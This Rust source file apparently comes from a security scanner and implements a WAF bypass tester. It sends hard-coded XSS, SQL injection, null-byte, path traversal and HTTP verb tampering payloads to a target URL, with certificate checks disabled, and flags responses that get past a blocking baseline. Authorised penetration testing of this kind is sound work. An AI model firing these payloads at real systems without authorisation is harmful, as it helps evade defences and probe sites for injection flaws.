use tracing::info;
use crate::events::{AppEvent, EventBus};
use crate::report::LiveUpdate;
use serde::{Deserialize, Serialize};
use reqwest::Client;
use std::time::{Duration, Instant};


/// Available bypass techniques.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub enum BypassTechnique {
    CaseVariation,
    UrlEncoding,
    DoubleUrlEncoding,
    UnicodeNormalization,
    CommentInsertion,
    NullByteInjection,
    HttpVerbTampering,
    PathTraversal,
}

impl std::fmt::Display for BypassTechnique {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::CaseVariation => write!(f, "Case Variation"),
            Self::UrlEncoding => write!(f, "URL Encoding"),
            Self::DoubleUrlEncoding => write!(f, "Double URL Encoding"),
            Self::UnicodeNormalization => write!(f, "Unicode Normalization"),
            Self::CommentInsertion => write!(f, "Comment Insertion"),
            Self::NullByteInjection => write!(f, "Null Byte Injection"),
            Self::HttpVerbTampering => write!(f, "HTTP Verb Tampering"),
            Self::PathTraversal => write!(f, "Path Traversal Normalization"),
        }
    }
}

/// Result of a single bypass attempt.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct BypassResult {
    pub technique: String,
    pub payload: String,
    pub status_code: u16,
    pub elapsed_ms: f64,
    pub bypassed: bool,
    pub response_preview: String,
}

/// Full report from running all bypass tests.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct BypassReport {
    pub target_url: String,
    pub results: Vec<BypassResult>,
    pub total_attempted: usize,
    pub total_bypassed: usize,
}

/// Incoming request for the bypass endpoint.
#[derive(Debug, Clone, Deserialize)]
pub struct BypassRequest {
    pub url: String,
    pub baseline_status: Option<u16>,
}

pub struct BypassTester {
    client: Client,
}

impl BypassTester {
    pub fn new() -> Self {
        Self {
            client: Client::builder()
                .timeout(Duration::from_secs(10))
                .danger_accept_invalid_certs(true)
                .redirect(reqwest::redirect::Policy::none())
                .build()
                .unwrap(),
        }
    }

    /// Generate all test payloads for each technique.
    fn generate_payloads() -> Vec<(BypassTechnique, String, String)> {
        vec![
            // Case Variation
            (BypassTechnique::CaseVariation,
             "<ScRiPt>alert(1)</ScRiPt>".to_string(),
             "XSS case variation".to_string()),
            (BypassTechnique::CaseVariation,
             "<IMG SRC=x oNeRrOr=alert(1)>".to_string(),
             "IMG tag case variation".to_string()),

            // URL Encoding
            (BypassTechnique::UrlEncoding,
             "%3cscript%3ealert(1)%3c/script%3e".to_string(),
             "Basic URL-encoded XSS".to_string()),
            (BypassTechnique::UrlEncoding,
             "%27%20OR%201%3D1%20--%20".to_string(),
             "URL-encoded SQLi".to_string()),

            // Double URL Encoding
            (BypassTechnique::DoubleUrlEncoding,
             "%253cscript%253ealert(1)%253c%252fscript%253e".to_string(),
             "Double URL-encoded XSS".to_string()),

            // Unicode Normalization
            (BypassTechnique::UnicodeNormalization,
             "\u{ff1c}script\u{ff1e}alert(1)\u{ff1c}/script\u{ff1e}".to_string(),
             "Fullwidth Unicode XSS".to_string()),

            // Comment Insertion
            (BypassTechnique::CommentInsertion,
             "<scr<!--x-->ipt>alert(1)</script>".to_string(),
             "HTML comment insertion".to_string()),
            (BypassTechnique::CommentInsertion,
             "SEL/**/ECT * FROM users".to_string(),
             "SQL comment insertion".to_string()),

            // Null Byte Injection
            (BypassTechnique::NullByteInjection,
             "<script%00>alert(1)</script>".to_string(),
             "Null byte in tag".to_string()),
            (BypassTechnique::NullByteInjection,
             "admin%00.php".to_string(),
             "Null byte path truncation".to_string()),

            // HTTP Verb Tampering
            (BypassTechnique::HttpVerbTampering,
             "PATCH".to_string(),
             "PATCH verb test".to_string()),
            (BypassTechnique::HttpVerbTampering,
             "OPTIONS".to_string(),
             "OPTIONS verb test".to_string()),

            // Path Traversal
            (BypassTechnique::PathTraversal,
             "/api//../admin".to_string(),
             "Double-dot path traversal".to_string()),
            (BypassTechnique::PathTraversal,
             "/api/..;/admin".to_string(),
             "Semicolon path traversal (Tomcat)".to_string()),
            (BypassTechnique::PathTraversal,
             "/api/%2e%2e/admin".to_string(),
             "URL-encoded path traversal".to_string()),
        ]
    }

    /// Run all bypass techniques against the target URL.
    pub async fn run(
        &self,
        url: &str,
        baseline_status: u16,
        event_bus: Option<&EventBus>,
    ) -> BypassReport {
        let payloads = Self::generate_payloads();
        let mut results = Vec::new();

        let log = |msg: String| {
            if let Some(bus) = event_bus {
                bus.emit(AppEvent::Log {
                    msg,
                    level: "info".to_string(),
                });
            }
        };

        log(format!("🛡️ WAF Bypass Test: Starting {} techniques against {}", payloads.len(), url));

        for (technique, payload, description) in &payloads {
            let (status, elapsed, body_preview) = match technique {
                BypassTechnique::HttpVerbTampering => {
                    // For verb tampering, we change the HTTP method
                    let method = reqwest::Method::from_bytes(payload.as_bytes())
                        .unwrap_or(reqwest::Method::GET);
                    self.send_request(url, Some(method), None).await
                }
                BypassTechnique::PathTraversal => {
                    // For path traversal, we append to the URL
                    let test_url = format!("{}{}", url.trim_end_matches('/'), payload);
                    self.send_request(&test_url, None, None).await
                }
                _ => {
                    // For injection payloads, append as query parameter
                    let separator = if url.contains('?') { "&" } else { "?" };
                    let test_url = format!("{}{}test={}", url, separator, payload);
                    self.send_request(&test_url, None, None).await
                }
            };

            // A bypass is detected when:
            // - The WAF would normally block (baseline 403/429)
            // - But a crafted payload gets through (200/300 range)
            let bypassed = baseline_status >= 400 && status < 400 && status > 0;

            let result = BypassResult {
                technique: format!("{}: {}", technique, description),
                payload: payload.clone(),
                status_code: status,
                elapsed_ms: elapsed,
                bypassed,
                response_preview: body_preview,
            };

            log(format!("Attempt: {} -> Status: {}, Time: {}ms", technique, status, elapsed));

            info!(
                technique = %technique,
                status = status,
                bypassed = bypassed,
                "WAF bypass attempt"
            );

            results.push(result);

            // Small delay between tests
            tokio::time::sleep(Duration::from_millis(200)).await;
        }

        let total_bypassed = results.iter().filter(|r| r.bypassed).count();
        log(format!(
            "✅ Bypass Test Complete: {}/{} techniques bypassed WAF",
            total_bypassed, results.len()
        ));

        BypassReport {
            target_url: url.to_string(),
            results,
            total_attempted: payloads.len(),
            total_bypassed,
        }
    }

    /// Send a single HTTP request and return (status, elapsed_ms, body_preview).
    async fn send_request(
        &self,
        url: &str,
        method: Option<reqwest::Method>,
        _body: Option<String>,
    ) -> (u16, f64, String) {
        let t0 = Instant::now();
        let m = method.unwrap_or(reqwest::Method::GET);

        match self.client.request(m, url).send().await {
            Ok(resp) => {
                let status = resp.status().as_u16();
                let elapsed = t0.elapsed().as_secs_f64() * 1000.0;
                let body = resp.text().await.unwrap_or_default();
                let preview: String = body.chars().take(100).collect();
                (status, elapsed, preview)
            }
            Err(e) => {
                let elapsed = t0.elapsed().as_secs_f64() * 1000.0;
                (0, elapsed, format!("Error: {}", e))
            }
        }
    }
}
